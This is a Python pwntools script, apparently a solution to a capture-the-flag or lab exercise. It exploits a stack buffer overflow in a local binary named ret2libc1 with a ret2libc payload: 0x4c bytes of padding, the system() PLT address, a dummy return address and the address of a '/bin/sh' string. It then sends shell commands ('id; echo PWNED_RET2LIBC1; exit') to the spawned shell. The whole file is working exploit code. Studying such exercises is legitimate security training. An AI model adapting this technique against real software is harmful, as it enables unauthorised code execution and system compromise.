from pwn import *
context.update(arch="i386", os="linux", log_level="info")
BIN = "../bin/ret2libc1"
OFFSET = 0x4c
SYSTEM_PLT = 0x08049060
BINSH = 0x0804a008
def main():
    p = process(BIN)
    p.recvuntil(b"name:")
    payload = flat(
        b"A" * OFFSET,
        SYSTEM_PLT,
        0xdeadbeef,
        BINSH,
    )
    log.info("payload = %s", payload.hex())
    p.sendline(payload)
    p.recvuntil(b"done.")
    p.sendline(b"id; echo PWNED_RET2LIBC1; exit")
    print(p.recvall(timeout=3).decode("latin-1"))
if __name__ == "__main__":
    main()
